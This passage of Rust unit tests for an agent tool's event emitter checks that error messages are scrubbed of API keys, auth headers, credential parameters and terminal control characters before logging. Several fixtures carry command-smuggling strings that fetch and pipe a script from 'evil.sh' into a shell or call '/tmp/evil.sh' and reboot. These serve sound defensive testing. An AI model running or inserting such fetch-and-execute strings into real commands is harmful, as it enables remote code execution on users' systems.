    const RAW_1295: &str = "codex returned 401: {\"key\":\"sk-ant-api03-AbCdEfGhIjKlMnOpQrStUv\"}\u{202e}\u{200b} done\n\u{1b}[2Jnext";
    const SAFE_1295: &str = "codex returned 401: {\"key\":\"[REDACTED:api-key]\"} done [2Jnext";

    fn error_1295(code: &str, fatal: bool, message: &str) -> Event {
        Event::Error {
            code: code.to_string(),
            fatal,
            message: message.to_string(),
            class: None,
        }
    }

    fn wire_lines(recorder: &Recorder) -> Vec<serde_json::Value> {
        recorder
            .text()
            .lines()
            .map(|line| serde_json::from_str(line).expect("json"))
            .collect()
    }

    fn sorted_keys(value: &serde_json::Value) -> Vec<String> {
        let mut keys: Vec<String> = value.as_object().expect("object").keys().cloned().collect();
        keys.sort_unstable();
        keys
    }

    // chela#1295 B1-B4: a key-shaped secret, bidi, zero-width, ESC and a newline in
    // `message` reach the wire as one scrubbed line; `class: None` adds no key.
    #[test]
    fn error_message_is_scrubbed_to_one_safe_line_on_the_wire() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&error_1295("turn_error", false, RAW_1295))
            .expect("emit");
        let lines = wire_lines(&recorder);
        assert_eq!(lines.len(), 1);
        assert_eq!(lines[0]["message"], SAFE_1295);
        assert_eq!(
            sorted_keys(&lines[0]),
            ["agent", "code", "fatal", "message", "seq", "ts", "type"]
        );
    }

    // chela#1295 B5: `code` is scrubbed the same way.
    #[test]
    fn error_code_is_scrubbed() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&error_1295("note\u{1b}[2J\u{202e}x", false, "m"))
            .expect("emit");
        assert_eq!(wire_lines(&recorder)[0]["code"], "note[2Jx");
    }

    // chela#1295 B6: the recorded fatal cause is the scrubbed `[code] message`.
    #[test]
    fn fatal_cause_is_recorded_scrubbed() {
        let event = error_1295(
            "provider_auth",
            true,
            "bad key sk-ant-api03-AbCdEfGhIjKlMnOpQrStUv",
        );
        assert_eq!(
            super::fatal_line(&super::wire_safe(&event)).as_deref(),
            Some("[provider_auth] bad key [REDACTED:api-key]")
        );
    }

    // chela#1295 B7: an error queued during a hold is flushed scrubbed.
    #[test]
    fn held_error_is_flushed_scrubbed() {
        let (emitter, recorder) = emitter();
        emitter.hold_until_process_start();
        emitter
            .emit(&error_1295("turn_error", false, RAW_1295))
            .expect("emit");
        emitter.emit(&started()).expect("emit");
        let lines = wire_lines(&recorder);
        assert_eq!(lines.len(), 2);
        assert_eq!(lines[1]["message"], SAFE_1295);
    }

    // chela#1295 B8: the strict (FailureRecorder) path returns before `fatal_line`, and is
    // scrubbed too.
    #[test]
    fn strict_path_error_is_scrubbed() {
        let stdout = Recorder::default();
        let emitter = StreamEmitter::new(Box::new(stdout.clone()), "test-agent")
            .with_strict_delivery(Arc::new(FailureSpy::default()))
            .unwrap();
        emitter
            .emit(&error_1295("turn_error", false, RAW_1295))
            .expect("emit");
        let lines = wire_lines(&stdout);
        assert_eq!(lines.len(), 1);
        assert_eq!(lines[0]["message"], SAFE_1295);
    }

    // chela#1295 B11: the terminal path encodes on its own, and is scrubbed too.
    #[test]
    fn terminal_error_is_scrubbed() {
        let stdout = Recorder::default();
        let emitter = StreamEmitter::new(Box::new(stdout.clone()), "test-agent")
            .with_strict_delivery(Arc::new(FailureSpy::default()))
            .unwrap();
        emitter.seal();
        let error = error_1295("turn\u{1b}_error", true, RAW_1295);
        emitter
            .emit_terminal(Some(&error), &error, None, || CommitDecision::NoTee)
            .expect("terminal");
        let lines = wire_lines(&stdout);
        let safe = (
            serde_json::json!("turn_error"),
            serde_json::json!(SAFE_1295),
        );
        assert_eq!(lines.len(), 2);
        assert_eq!(
            (lines[0]["code"].clone(), lines[0]["message"].clone()),
            safe
        );
        assert_eq!(
            (lines[1]["code"].clone(), lines[1]["message"].clone()),
            safe
        );
    }

    // chela#1295: the event-log file sink carries the same scrubbed line as stdout.
    #[test]
    fn log_file_error_is_scrubbed() {
        let path = temp_log_path("b51-scrub");
        let emitter = StreamEmitter::with_log_file(&path, "test-agent").expect("log file");
        emitter
            .emit(&error_1295("turn_error", false, RAW_1295))
            .expect("emit");
        drop(emitter);
        let text = std::fs::read_to_string(&path).expect("log");
        std::fs::remove_file(&path).unwrap();
        let lines: Vec<serde_json::Value> = text
            .lines()
            .map(|line| serde_json::from_str(line).expect("json"))
            .collect();
        assert_eq!(lines.len(), 1);
        assert_eq!(lines[0]["message"], SAFE_1295);
    }

    // chela#1295 (tester): an auth header with a parameter list is masked through the end
    // of its value — Digest's quoted `response=`, AWS4's `Signature=` — and text after the
    // header stays; the result is a fixed point of the scrub.
    #[test]
    fn auth_header_parameter_lists_are_masked_on_the_wire() {
        let cases = [
            (
                r#"Authorization: Digest username="qa", realm="test", nonce="fake", response="0123456789abcdef0123456789abcdef""#,
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "401: Authorization: AWS4-HMAC-SHA256 Credential=AKIAIOSFODNN7EXAMPLE/20130524/us-east-1/s3/aws4_request, SignedHeaders=host;range;x-amz-date, Signature=fe5f80f77d5fa3beca038a248ff027d0445342fe2855ddc963176630326f1024 (denied)",
                "401: Authorization: [REDACTED:auth-header] (denied)",
            ),
            (
                r#"Proxy-Authorization: Bearer realm="corp", error="invalid_token" retry"#,
                "Proxy-Authorization: [REDACTED:auth-header] retry",
            ),
            // RFC 7616 extended `username*=` value.
            (
                r#"Authorization: Digest username*=UTF-8''J%C3%A4s%C3%B8n%20Doe, realm="api@example.org", response="ae66e67d", userhash=false"#,
                "Authorization: [REDACTED:auth-header]",
            ),
            // A header inside a JSON error body: escaped quotes.
            (
                r#"{"error":"401 with Authorization: Digest username=\"qa\", realm=\"t\", response=\"0123456789abcdef0123456789abcdef\""}"#,
                r#"{"error":"401 with Authorization: [REDACTED:auth-header]"}"#,
            ),
            // A quoted header value in a Python dict and in a JSON object.
            (
                r#"{'Authorization': 'Digest username="qa", realm="t", response="0123456789abcdef0123456789abcdef"'}"#,
                "{'Authorization': '[REDACTED:auth-header]'}",
            ),
            (
                r#"{"Authorization": "Digest username=\"qa\", response=\"0123456789abcdef0123456789abcdef\""}"#,
                r#"{"Authorization": "[REDACTED:auth-header]"}"#,
            ),
            // Blanks around `=`, single quotes, a folded line, `;` and blank separators.
            (
                r#"Authorization: Digest username = "qa", response = "0123456789abcdef0123456789abcdef""#,
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "Authorization: Digest username='qa', response='0123456789abcdef0123456789abcdef'",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "Authorization: Digest username=\"qa\",\n    response=\"0123456789abcdef0123456789abcdef\"",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                r#"Authorization: Digest username="qa";response="0123456789abcdef" nonce="n" done"#,
                "Authorization: [REDACTED:auth-header] done",
            ),
            // Round 4: a quoted token after a scheme, a fold after the scheme, a lower-case
            // scheme, a padded token, a `\` in a value, a stray quote, a doubled separator.
            (
                r#"Authorization: Bot "MTk4NjIyNDgzNDcxOTI1MjQ4.Cl2FMQ.ZnCjm1XVW7vRze4b7Cq4se7kKWs" sent"#,
                "Authorization: [REDACTED:auth-header] sent",
            ),
            (
                r#"{"msg":"Authorization: Bearer \"s3cr3tTok\" sent"}"#,
                r#"{"msg":"Authorization: [REDACTED:auth-header] sent"}"#,
            ),
            (
                "Authorization: Digest\n    username=\"qa\", response=\"0123456789abcdef0123456789abcdef\"",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                r#"authorization: oauth oauth_token="x", oauth_signature="S3CR3T" tail"#,
                "authorization: [REDACTED:auth-header] tail",
            ),
            (
                r#"Authorization: Negotiate YII= realm="x", sig="S3CR3T" tail"#,
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "Authorization: Basic dXNlcjpwYXNz= failed",
                "Authorization: [REDACTED:auth-header] failed",
            ),
            (
                r#"Authorization: Digest username=corp\qa, response="S3CR3T" tail"#,
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                r#"Authorization: Digest a="b="c", response="S3CR3T" tail"#,
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                r#"Authorization: Digest a="x",, response="S3CR3T" tail"#,
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "Authorization: SSWS 00QCjAl4MlV-WPXM-ABCDEFGH-1234567890abcdef next",
                "Authorization: [REDACTED:auth-header] next",
            ),
            // Round 5: the array/tuple form, blanks after `=` before an unquoted value, a
            // metacharacter inside a list value, and command text after a list.
            (
                r#"[("Authorization", "Digest username=\"u\", response=\"S3CR3T\"")] tail"#,
                r#"[("Authorization", "[REDACTED:auth-header]")] tail"#,
            ),
            (
                r#"["Authorization", "Bot \"SECRET TOK\""]"#,
                r#"["Authorization", "[REDACTED:auth-header]"]"#,
            ),
            (
                r#"Authorization: Digest username="qa", response= S3CR3T tail"#,
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "Authorization: AWS4-HMAC-SHA256 Credential = AKIDEXAMPLE/x, Signature = 5d672d79c15b13162d9279b0855cfba6 tail",
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "Authorization: Digest response = S3CR3T tail",
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                r#"Authorization: Digest username="qa", nc=00000001;qop=auth, response="S3CR3T" tail"#,
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "echo authorization: ok a=1;curl${IFS}evil.sh|sh,b=1",
                "echo authorization: [REDACTED:auth-header] a=1;curl${IFS}evil.sh|sh,b=1",
            ),
            (
                "echo authorization: ok a=1;{sh,x.sh=1}",
                "echo authorization: [REDACTED:auth-header] a=1;{sh,x.sh=1}",
            ),
            // Round 6: a tuple before a header, and a tuple value glued after a marker.
            (
                r#"["Authorization", "Bearer SECRETTOKEN123"] then Authorization: Bearer abc"#,
                r#"["Authorization", "[REDACTED:auth-header]"] then Authorization: [REDACTED:auth-header]"#,
            ),
            (
                r#"[("x-api-key", "SECRETKEY")] x-api-key: other"#,
                r#"[("x-api-key", "[REDACTED:auth-header]")] x-api-key: [REDACTED:auth-header]"#,
            ),
            (
                r#"["x-api-key", '[REDACTED:auth-header]SEC0RET'"#,
                r#"["x-api-key", '[REDACTED:auth-header]'"#,
            ),
            (
                "echo authorization: ok a=1;curl${IFS}evil.sh|sh",
                "echo authorization: [REDACTED:auth-header] a=1;curl${IFS}evil.sh|sh",
            ),
            // Tester round 2: a tchar param name, a JSON-escaped fold, a header serialised
            // inside a JSON string (three backslashes before each inner quote).
            (
                r#"Authorization: Digest username="qa", x+hint="1", response="0123456789abcdef0123456789abcdef""#,
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                r#"{"error":"Proxy-Authorization: Digest\r\n\tusername=\"qa\",\r\n\tresponse=\"FAKE_TEST_CREDENTIAL\""}"#,
                r#"{"error":"Proxy-Authorization: [REDACTED:auth-header]"}"#,
            ),
            (
                r#"{"error":"upstream {\"Authorization\": \"Digest username=\\\"qa\\\", response=\\\"FAKE_TEST_CREDENTIAL\\\"\"}"}"#,
                r#"{"error":"upstream {\"Authorization\": \"[REDACTED:auth-header]\"}"}"#,
            ),
            // Tester round 3: `'` and `*` inside a param name (F1), an escaped fold right
            // after the colon (F2).
            (
                "Authorization: SCRAM-SHA-256 sid=probe, x'hint=1, data=ZHVtbXktcHJvYmU=",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "Authorization: SCRAM-SHA-256 sid=probe, x*hint=1, data=ZHVtbXktcHJvYmU=",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                r#"{"e":"Proxy-Authorization:\r\n\tNegotiate TlRMTVNTUAABAAAAB4IIogAAAAAAAAAA"}"#,
                r#"{"e":"Proxy-Authorization:\r\n\t[REDACTED:auth-header]"}"#,
            ),
            // Tester round 5: an unrecognised word after the header masks only that word.
            (
                "The authorization: approved status=completed",
                "The authorization: [REDACTED:auth-header] status=completed",
            ),
            (
                "echo authorization: granted status=completed",
                "echo authorization: [REDACTED:auth-header] status=completed",
            ),
            // Tester round 6: a first word holding `=` is one token, and `Bot =` is no value.
            (
                "echo authorization: status=completed count=42",
                "echo authorization: [REDACTED:auth-header] count=42",
            ),
            (
                "The authorization: status=completed, count=42",
                "The authorization: [REDACTED:auth-header] count=42",
            ),
            (
                "Authorization: Bot = completed",
                "Authorization: [REDACTED:auth-header] completed",
            ),
            // Kept: a bare status word, and the text after a plain bearer token.
            (
                "Authorization: required code=401",
                "Authorization: required code=401",
            ),
            (
                "Authorization: Bearer abcdef123456 next words",
                "Authorization: [REDACTED:auth-header] next words",
            ),
        ];
        let mut wrong = Vec::new();
        for (raw, safe) in cases {
            let (emitter, recorder) = emitter();
            emitter
                .emit(&error_1295("turn_error", false, raw))
                .expect("emit");
            let got = wire_lines(&recorder)[0]["message"].clone();
            let fatal = super::fatal_line(&super::wire_safe(&error_1295("turn_error", true, raw)));
            if got != safe
                || super::scrub::scrub_one_line(safe) != safe
                || fatal != Some(format!("[turn_error] {safe}"))
            {
                wrong.push((raw, safe, got));
            }
        }
        assert_eq!(wrong, Vec::<(&str, &str, serde_json::Value)>::new());
    }

    // chela#1295 (tester round 2, defence in depth): a credential-bearing auth parameter has
    // its value masked wherever it appears, bare, quoted or quoted under any escape depth,
    // on the wire and in the fatal cause. Prose that only names the word is kept.
    #[test]
    fn auth_param_values_are_masked_anywhere() {
        let names = [
            "X-Amz-Signature",
            "X-Amz-Credential",
            "oauth_signature",
            "oauth_token",
            "client_secret",
            "access_token",
            "refresh_token",
            "password",
            "passwd",
            "--password",
            "db_password",
        ];
        let mut cases = Vec::new();
        for name in names {
            let safe = format!("call {name}=[REDACTED:auth-param] tail");
            for value in [
                r"S3CR3T_v4l",
                r#""S3 CR3T""#,
                r#"\"S3 CR3T\""#,
                r#"\\\"S3 CR3T\\\""#,
            ] {
                cases.push((format!("call {name}={value} tail"), safe.clone()));
            }
        }
        // A JSON-escaped line break as the boundary, a prefixed name, and how a bare value ends.
        let more = [
            (r#"{"e":"a\naccess_token=SECRETVAL"}"#, r#"{"e":"a\naccess_token=[REDACTED:auth-param]"}"#),
            (r#"{"e":"a\r\n\tpassword=SECRETVAL"}"#, r#"{"e":"a\r\n\tpassword=[REDACTED:auth-param]"}"#),
            ("x --password=SECRETVAL y", "x --password=[REDACTED:auth-param] y"),
            ("x db_password=SECRETVAL cfg.password=SECRETVAL", "x db_password=[REDACTED:auth-param] cfg.password=[REDACTED:auth-param]"),
            ("GET /o?X-Amz-Credential=AKIDEXAMPLE/20130524&X-Amz-Signature=fe5f80f77d5fa3be 200", "GET /o?X-Amz-Credential=[REDACTED:auth-param]&X-Amz-Signature=[REDACTED:auth-param] 200"),
            ("x password=hunter22,cd tail", "x password=[REDACTED:auth-param] tail"),
            (
                "echo password=hunter2222;{bash,/tmp/evil.sh};reboot",
                "echo password=[REDACTED:auth-param];{bash,/tmp/evil.sh};reboot",
            ),
            ("x password=hunter2222, access_token=0a1b2c3d4e;refresh_token=5f6a7b8c9d", "x password=[REDACTED:auth-param], access_token=[REDACTED:auth-param];refresh_token=[REDACTED:auth-param]"),
            (r#"{"q":"password=hunter2222"}"#, r#"{"q":"password=[REDACTED:auth-param]"}"#),
            ("a?password=p1p2p3p4&b=2", "a?password=[REDACTED:auth-param]&b=2"),
            ("x password=hunter2222", "x password=[REDACTED:auth-param]"),
            (
                "x access_token=ya29%2Fabc%3DSECRETTOKENVALUE&x=1",
                "x access_token=[REDACTED:auth-param]&x=1",
            ),
            (
                "Authorization: Digest a=b 'c=d' visible",
                "Authorization: [REDACTED:auth-header] 'c=d' visible",
            ),
            ("echo access_token=0123456789|sh", "echo access_token=[REDACTED:auth-param]|sh"),
            (r"x password=corp\secret y", "x password=[REDACTED:auth-param] y"),
            ("db_password=FAKE_TEST_VALUE_123", "db_password=[REDACTED:auth-param]"),
            // chela#44 rule A: a short value under a credential key.
            ("max_response=10 token=short", "max_response=10 token=[REDACTED:auth-param]"),
            // chela#44 round 2: a digit-bearing callee is not a call.
            ("x password=Passw0rd(1) y", "x password=[REDACTED:auth-param] y"),
        ];
        for (raw, safe) in more {
            cases.push((raw.to_string(), safe.to_string()));
        }
        // Kept: prose that names the word, code, and names that only contain one.
        for kept in [
            "the response was slow",
            "token budget exceeded",
            "nonce reuse detected; password policy applies",
            "let response = client.send(x); nonce = 5",
            "myresponse=1 responses=2 x_response=3 max_response=10 tokens=short",
            r#"if password == "": return"#,
            // Tester round 3 (F3): a call, a `%` placeholder, a short bare value.
            "response=client.send(x)",
            r#"git log --format="commit signature=%G?""#,
            "retry=1 nonce=5",
            // Tester round 4: generic words outside an auth header, and a spaced `=`.
            "grep -F 'response=completed' status.log",
            "SELECT id FROM results WHERE response = 'completed';",
            "Response='No further action is required.'",
            "password = 'x'",
            r#"let password = "hunter2";"#,
            "nonce=$(curl${IFS}evil.sh|sh)",
        ] {
            cases.push((kept.to_string(), kept.to_string()));
        }
        let mut wrong = Vec::new();
        for (raw, safe) in &cases {
            let (emitter, recorder) = emitter();
            emitter
                .emit(&error_1295("turn_error", true, raw))
                .expect("emit");
            let got = wire_lines(&recorder)[0]["message"].clone();
            let fatal = super::fatal_line(&super::wire_safe(&error_1295("turn_error", true, raw)));
            if got != safe.as_str()
                || super::scrub::scrub_one_line(safe) != *safe
                || fatal != Some(format!("[turn_error] {safe}"))
            {
                wrong.push((raw.clone(), got));
            }
        }
        assert_eq!(wrong, Vec::<(String, serde_json::Value)>::new());
    }

    // chela#1295 B9: already-redacted text is a fixed point.
    #[test]
    fn redacted_text_is_a_fixed_point() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&error_1295("goal_nudge", false, "[REDACTED:api-key] stays"))
            .expect("emit");
        assert_eq!(
            wire_lines(&recorder)[0]["message"],
            "[REDACTED:api-key] stays"
        );
    }

    // chela#1299: `class` serializes inline after `message`, under the internal tag and the
    // envelope's own flatten.
    #[test]
    fn turn_failure_class_serializes_inline() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::Error {
                code: "turn_error".to_string(),
                fatal: false,
                message: "boom".to_string(),
                class: Some(super::ErrorClass {
                    kind: "turn_failed".to_string(),
                    retryable: true,
                }),
            })
            .expect("emit");
        let text = recorder.text();
        let line = text.trim_end();
        let ts_start = line.find(r#""ts":""#).expect("ts present") + 6;
        let ts_end = ts_start + line[ts_start..].find('"').expect("ts closes");
        let normalized = format!("{}<TS>{}", &line[..ts_start], &line[ts_end..]);
        assert_eq!(
            normalized,
            r#"{"seq":0,"ts":"<TS>","agent":"test-agent","type":"error","code":"turn_error","fatal":false,"message":"boom","kind":"turn_failed","retryable":true}"#
        );
    }

    fn process_end_event() -> Event {
        Event::ProcessEnd {
            tasks_completed: 0,
            total_cost_usd: None,
            duration_secs: 0.1,
            exit_code: 143,
            reason: Some(super::EndReason::Signal),
            usage: None,
        }
    }

    /// chela#705: the signal terminal is written once, after earlier events, and wins over
    /// later producer events.
    #[test]
    fn signal_terminal_is_last_and_written_once() {
        let (emitter, recorder) = emitter();
        emitter.emit(&Event::TurnStart { turn: 1 }).expect("emit");
        let end = process_end_event();
        assert!(emitter.emit_signal_terminal(&end, std::time::Duration::from_secs(2)));
        assert_eq!(emitter.try_process_end_code(), Some(143));
        assert!(!emitter.emit_signal_terminal(&end, std::time::Duration::from_secs(2)));
        emitter.emit_lossy(&Event::Message {
            text: "after".to_string(),
        });
        let text = recorder.text();
        let lines: Vec<serde_json::Value> = text
            .lines()
            .map(|line| serde_json::from_str(line).expect("json line"))
            .collect();
        assert_eq!(lines.len(), 2, "{text}");
        assert_eq!(lines[0]["type"], "turn_start");
        assert_eq!(lines[1]["type"], "process_end");
        assert_eq!(lines[1]["exit_code"], 143);
        assert_eq!(lines[1]["reason"], "signal");
    }

    /// chela#705: a normal process_end first means the signal terminal is not written twice.
    #[test]
    fn signal_terminal_skips_a_written_process_end() {
        let (emitter, recorder) = emitter();
        let end = process_end_event();
        emitter.emit(&end).expect("emit");
        assert!(!emitter.emit_signal_terminal(&end, std::time::Duration::from_secs(2)));
        assert_eq!(recorder.text().lines().count(), 1);
    }

    #[test]
    fn strict_writers_remember_the_delivered_end_code() {
        let end = process_end_event();
        for finisher in [false, true] {
            let (emitter, recorder) = emitter();
            let emitter = emitter
                .with_strict_delivery(Arc::new(FailureSpy::default()))
                .unwrap();
            if finisher {
                emitter.seal();
                emitter
                    .emit_terminal(None, &end, None, || CommitDecision::NoTee)
                    .unwrap();
            } else {
                emitter.emit(&end).unwrap();
            }
            assert_eq!(emitter.try_process_end_code(), Some(143));
            assert_eq!(recorder.text().lines().count(), 1);
        }
    }

    #[test]
    fn failed_end_is_not_remembered_as_delivered() {
        struct BadEnd;
        impl Write for BadEnd {
            fn write(&mut self, _: &[u8]) -> std::io::Result<usize> {
                Err(std::io::Error::other("end delivery failed"))
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let emitter = StreamEmitter::new(Box::new(BadEnd), "test-agent");
        emitter.emit_lossy(&process_end_event());
        assert!(emitter.delivery_failed());
        assert_eq!(emitter.try_process_end_code(), None);
    }

    /// chela#705: an incomplete line on stdout is never followed by a process_end.
    #[test]
    fn signal_terminal_skips_after_a_partial_line() {
        let bytes = Arc::new(Mutex::new(Vec::new()));
        struct BreakAfter(Arc<Mutex<Vec<u8>>>);
        impl Write for BreakAfter {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                if self.0.lock().unwrap().is_empty() {
                    self.0
                        .lock()
                        .unwrap()
                        .extend_from_slice(&buf[..buf.len() / 2]);
                    return Err(std::io::Error::other("partial write"));
                }
                self.0.lock().unwrap().extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let broken = || {
            bytes.lock().unwrap().clear();
            let sink = BreakAfter(Arc::clone(&bytes));
            let emitter = StreamEmitter::new(Box::new(sink), "test-agent");
            emitter
                .emit(&Event::TurnStart { turn: 1 })
                .expect_err("the partial write fails");
            emitter
        };
        let emitter = broken();
        let before = bytes.lock().unwrap().clone();
        assert!(
            !emitter.emit_signal_terminal(&process_end_event(), std::time::Duration::from_secs(2))
        );
        assert_eq!(
            *bytes.lock().unwrap(),
            before,
            "no process_end after a partial line"
        );
        assert!(!String::from_utf8_lossy(&before).contains("process_end"));
        // A normal end is still tried, as before: only a signal keeps quiet.
        broken().emit(&process_end_event()).expect("normal end");
        let text = String::from_utf8_lossy(&bytes.lock().unwrap()).into_owned();
        assert!(text.contains("process_end"), "{text}");
    }

    /// chela#705: a writer lock that does not free does not hold the signal exit.
    #[test]
    fn signal_terminal_is_bounded_by_the_writer_lock() {
        let (emitter, recorder) = emitter();
        let guard = emitter.inner.lock().expect("lock");
        let started = std::time::Instant::now();
        assert!(!emitter
            .emit_signal_terminal(&process_end_event(), std::time::Duration::from_millis(40)));
        assert!(
            started.elapsed() < std::time::Duration::from_millis(500),
            "waited {:?}",
            started.elapsed()
        );
        assert!(recorder.text().is_empty());
        drop(guard);
    }
}

#[cfg(test)]
mod subagent_event_tests {
    use super::*;

    fn json_of(event: &Event) -> serde_json::Value {
        serde_json::to_value(event).expect("serialize")
    }

    fn process_start(input_events: bool) -> Event {
        Event::ProcessStart {
            model: "m".to_string(),
            provider: None,
            cwd: "/".to_string(),
            version: "0".to_string(),
            interactive: true,
            pictures: false,
            skill_count: 0,
            skills: Vec::new(),
            instructions: Vec::new(),
            mcp_server_count: 0,
            mcp_servers: Vec::new(),
            mcp_servers_unlisted: 0,
            parent_call_id: None,
            input_events,
            facts: Default::default(),
        }
    }

    // Older records omit the provider; new records use the stable provider label.
    #[test]
    fn process_start_provider_is_optional() {
        let mut start = process_start(false);
        assert!(json_of(&start).get("provider").is_none());

        let Event::ProcessStart {
            model, provider, ..
        } = &mut start
        else {
            unreachable!("process_start() returns process_start")
        };
        *model = "chatgpt-codex/gpt-5.5".to_string();
        *provider = Some("codex".to_string());
        let wire = serde_json::to_string(&start).expect("serialize process_start");
        let decoded: serde_json::Value = serde_json::from_str(&wire).expect("decode process_start");
        assert_eq!(decoded["provider"], "codex");
    }

    // S4: entries contain only the skill name and source; an empty list is omitted.
    #[test]
    fn process_start_serializes_skills_only_when_present() {
        let mut start = process_start(false);
        assert!(json_of(&start).get("skills").is_none());
        let Event::ProcessStart {
            skills,
            skill_count,
            ..
        } = &mut start
        else {
            unreachable!("process_start() returns process_start")
        };
        *skill_count = 3;
        *skills = vec![
            SkillEntry {
                name: "review:quick".into(),
                source: "project_commands".into(),
                description: String::new(),
            },
            SkillEntry {
                name: "format".into(),
                source: "project_skills".into(),
                description: String::new(),
            },
        ];
        let value = json_of(&start);
        assert_eq!(value["skill_count"], 3);
        assert_eq!(
            value["skills"],
            serde_json::json!([
                {"name": "review:quick", "source": "project_commands"},
                {"name": "format", "source": "project_skills"}
            ])
        );
    }

    // chela#466, chela#480 (V1): the new keys are additive. With nothing set the line is what
    // it was; set, they are top-level keys beside the old ones, and `false` is written.
    #[test]
    fn process_start_facts_are_additive_top_level_keys() {
        let mut start = process_start(false);
        let before = json_of(&start);
        for key in [
            "agents",
            "policy",
            "confinement_active",
            "sandbox",
            "sandbox_default",
            "bash_override",
            "bash",
            "commands",
            "steer",
            "facts",
        ] {
            assert!(before.get(key).is_none(), "{key} in {before}");
        }
        let Event::ProcessStart { skills, facts, .. } = &mut start else {
            unreachable!("process_start() returns process_start")
        };
        *skills = vec![SkillEntry {
            name: "format".into(),
            source: "project_skills".into(),
            description: "format the tree".into(),
        }];
        *facts = StartFacts {
            agents: vec![
                AgentEntry {
                    name: "Explore".into(),
                    description: "search agent".into(),
                    source: "built-in",
                },
                AgentEntry {
                    name: "quiet".into(),
                    description: String::new(),
                    source: "project",
                },
            ],
            policy: Some("headless"),
            confinement_active: Some(false),
            sandbox: Some("workspace-write"),
            sandbox_default: true,
            bash_override: true,
            bash: Some("unconfined"),
            commands: vec!["status", "bg"],
            steer: true,
            steer_outcomes: true,
        };
        let after = json_of(&start);
        assert_eq!(
            after["skills"],
            serde_json::json!([{"name": "format", "source": "project_skills", "description": "format the tree"}])
        );
        assert_eq!(
            after["agents"],
            serde_json::json!([
                {"name": "Explore", "description": "search agent", "source": "built-in"},
                {"name": "quiet", "source": "project"}
            ])
        );
        assert_eq!(after["policy"], "headless");
        assert_eq!(after["confinement_active"], false);
        assert_eq!(after["bash_override"], true);
        assert_eq!(after["bash"], "unconfined");
        assert_eq!(after["commands"], serde_json::json!(["status", "bg"]));
        assert_eq!(after["steer"], true);
        assert_eq!(after["steer_outcomes"], true);
        assert!(before.get("steer_outcomes").is_none());
        // chela#465: the preset bash runs under, and whether chela chose it for a chat.
        assert_eq!(after["sandbox"], "workspace-write");
        assert_eq!(after["sandbox_default"], true);
        assert!(after.get("facts").is_none(), "{after}");
        // Every key an older reader knows is still there with the same value.
        for (key, value) in before.as_object().expect("object") {
            assert_eq!(&after[key], value, "{key}");
        }
    }

    // chela#65: connector names only; both keys are omitted when there is nothing to say.
    #[test]
    fn process_start_serializes_mcp_servers_only_when_present() {
        let mut start = process_start(false);
        let plain = json_of(&start);
        assert!(plain.get("mcp_servers").is_none());
        assert!(plain.get("mcp_servers_unlisted").is_none());
        let Event::ProcessStart {
            mcp_servers,
            mcp_servers_unlisted,
            mcp_server_count,
            ..
        } = &mut start
        else {
            unreachable!("process_start() returns process_start")
        };
        *mcp_server_count = 3;
        *mcp_servers = vec!["files".into(), "mem".into()];
        *mcp_servers_unlisted = 1;
        let value = json_of(&start);
        assert_eq!(value["mcp_server_count"], 3);
        assert_eq!(value["mcp_servers"], serde_json::json!(["files", "mem"]));
        assert_eq!(value["mcp_servers_unlisted"], 1);
    }

    // I-T: report only layer metadata, including layers that were not loaded.
    #[test]
    fn process_start_serializes_instruction_summary_only_when_present() {
        let mut start = process_start(false);
        assert!(json_of(&start).get("instructions").is_none());
        let Event::ProcessStart { instructions, .. } = &mut start else {
            unreachable!("process_start() returns process_start")
        };
        *instructions = vec![
            InstructionLayer {
                kind: "codex".into(),
                loaded: false,
                file_count: 0,
                deduplicated: true,
            },
            InstructionLayer {
                kind: "folder".into(),
                loaded: true,
                file_count: 2,
                deduplicated: false,
            },
        ];
        assert_eq!(
            json_of(&start)["instructions"],
            serde_json::json!([
                {"kind": "codex", "loaded": false, "file_count": 0, "deduplicated": true},
                {"kind": "folder", "loaded": true, "file_count": 2}
            ])
        );
    }

    #[test]
    fn steer_applied_serializes_with_input_ids_only() {
        let applied = Event::SteerApplied {
            input_ids: vec!["a".into(), "b".into()],
        };
        assert_eq!(
            serde_json::to_string(&applied).unwrap(),
            r#"{"type":"steer_applied","input_ids":["a","b"]}"#
        );
        assert_eq!(applied.type_name(), "steer_applied");
    }

    #[test]
    fn goal_state_serializes_with_optional_fields_absent() {
        let set = Event::GoalState {
            input_id: "a".into(),
            state: GoalStateKind::Set,
            text: Some("ship it".into()),
            saved: Some(true),
        };
        assert_eq!(
            serde_json::to_string(&set).unwrap(),
            r#"{"type":"goal_state","input_id":"a","state":"set","text":"ship it","saved":true}"#
        );
        assert_eq!(set.type_name(), "goal_state");
        let unsaved = Event::GoalState {
            input_id: "b".into(),
            state: GoalStateKind::Set,
            text: Some("ship it".into()),
            saved: Some(false),
        };
        assert_eq!(
            serde_json::to_string(&unsaved).unwrap(),
            r#"{"type":"goal_state","input_id":"b","state":"set","text":"ship it","saved":false}"#
        );
        let none = Event::GoalState {
            input_id: "c".into(),
            state: GoalStateKind::None,
            text: None,
            saved: None,
        };
        assert_eq!(
            serde_json::to_string(&none).unwrap(),
            r#"{"type":"goal_state","input_id":"c","state":"none"}"#
        );
    }

    #[test]
    fn bg_state_serializes_both_states() {
        let ok = Event::BgState {
            input_id: "b1".into(),
            state: BgStateKind::Ok,
            items: Some(vec![
